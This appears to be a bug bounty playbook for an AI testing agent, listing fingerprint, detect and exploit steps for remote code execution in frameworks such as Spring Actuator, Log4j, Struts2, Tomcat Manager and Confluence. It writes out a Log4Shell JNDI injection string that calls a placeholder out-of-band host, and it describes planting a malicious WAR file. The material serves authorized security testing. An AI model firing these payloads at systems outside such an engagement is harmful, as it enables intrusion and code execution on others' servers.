# Framework quick-wins — per-framework 1-request RCE chains

Each of these follows the same shape: fingerprint → detect the specific vulnerable configuration/version → exploit with a single bounded request → submittable-or-N/A judgment. Treat these as a fast first pass once `bb-understand`'s tech-stack section or `httpx -tech-detect` flags a matching framework — not a replacement for the rest of `bb-test`, but frequently the highest-value hour on a freshly-fingerprinted stack.

Version-gate every entry here. Fingerprinting a framework name is not fingerprinting a vulnerable version — firing a known CVE payload blind at an unconfirmed version wastes requests, can trip WAF/IDS alerting for no gain, and produces an embarrassing false "it didn't work" conclusion when the real issue was testing the wrong CVE for the version present.

## Spring Boot Actuator / SpEL / Cloud Gateway

- **Fingerprint**: `/actuator` or `/actuator/health` reachable at all.
- **Detect**: which actuator endpoints are exposed beyond `health` — `/actuator/env` (leaks config/secrets), `/actuator/heapdump` (full heap dump, frequently contains credentials), `/actuator/gateway/routes` (if Spring Cloud Gateway, route configuration can sometimes be manipulated via the actuator API itself to inject a SpEL expression that evaluates on the next request).
- **Exploit**: SpEL injection via a crafted gateway route filter, or a direct SpEL-evaluating parameter elsewhere in the app, is a known RCE primitive — confirm with a bounded expression, output via OOB if not reflected.
- **N/A path**: if `/actuator/env` and `/actuator/heapdump` are both unreachable and no SpEL-evaluating input exists, this is a dead end — don't force it.

## Log4Shell (Log4j JNDI)

- **Fingerprint**: any Java backend, especially one logging user-controlled input (User-Agent, a custom header, a form field) at a log level the app actually uses.
- **Detect/Exploit in one step**: inject `${jndi:ldap://<oob-host>/a}` (use `bbhunt oob <eng> payload --tag` for the host) into a likely-logged field and check for a callback. A hit confirms Log4Shell in one request.
- **Version check before reporting**: confirm the actual Log4j version if a stack trace or dependency manifest is reachable — this one's old enough now that an unpatched instance is itself worth noting as severely overdue, but double-check you're not chasing a version that's already patched against a *different* bypass variant.

## Fastjson / Jackson AutoType

- **Fingerprint**: Java backend accepting JSON where the request/response suggests Fastjson or Jackson with polymorphic type handling enabled (`@class`/`@type` fields visible in request or response bodies).
- **Exploit**: a crafted JSON payload with an `@type` referencing a known-exploitable class — version-dependent, check the fingerprinted version against known-bypassed-blacklist versions before assuming a specific payload works.

## ThinkPHP

- **Fingerprint**: `X-Powered-By: ThinkPHP` or ThinkPHP-specific error page format.
- **Exploit**: several ThinkPHP versions have known unauthenticated RCE via crafted method/controller-invocation parameters that reach a dangerous PHP function — check the fingerprinted version against known CVEs for that specific version before firing a payload blind.

## Flask/Werkzeug debug-console PIN recovery

- **Fingerprint**: Werkzeug debugger banner or stack-trace page reachable (debug mode left on in what should be a production deployment).
- **Exploit**: the Werkzeug debug console is protected by a PIN derived from several machine/app-specific values; if enough of those values leak via other disclosed information, the PIN can be reconstructed and the debug console used for direct code execution.
- **N/A path**: if debug mode is on but the PIN inputs aren't recoverable, note the debug-mode exposure as its own (lower-severity) finding rather than forcing a PIN-recovery chase that isn't going anywhere.

## Tomcat Manager

- **Fingerprint**: `/manager/html` reachable.
- **Exploit**: default or weak credentials on the Manager app allow deploying a malicious WAR file for direct RCE — try default credential pairs first (documented, low-effort), don't brute-force beyond a handful of known defaults (and never beyond what `.claude-settings.json`'s deny list permits).

## Struts2 OGNL

- **Fingerprint**: `.action` paths, Struts2-specific error pages.
- **Exploit**: numerous historical Struts2 CVEs stem from OGNL expression evaluation reachable via crafted HTTP headers (notably `Content-Type` in several CVEs) — check the fingerprinted version against the specific CVE's affected range before firing a payload, since many public PoCs are version-specific and silently fail (not "fixed," just wrong CVE for this version) against a mismatched target.

## Apache OFBiz

- **Fingerprint**: OFBiz-specific login page / error structure.
- **Exploit**: several chained auth-bypass-to-RCE CVEs exist via crafted ViewMap/XML-RPC requests — version-check before attempting, same pattern as above.

## Confluence OGNL

- **Fingerprint**: Confluence-specific banner/version string, often visible unauthenticated on the login page footer.
- **Exploit**: several Confluence CVEs allow unauthenticated OGNL injection via crafted URL paths — version-check against the specific CVE range; Confluence version disclosure is usually trivial, making this check cheap to do properly before firing anything.
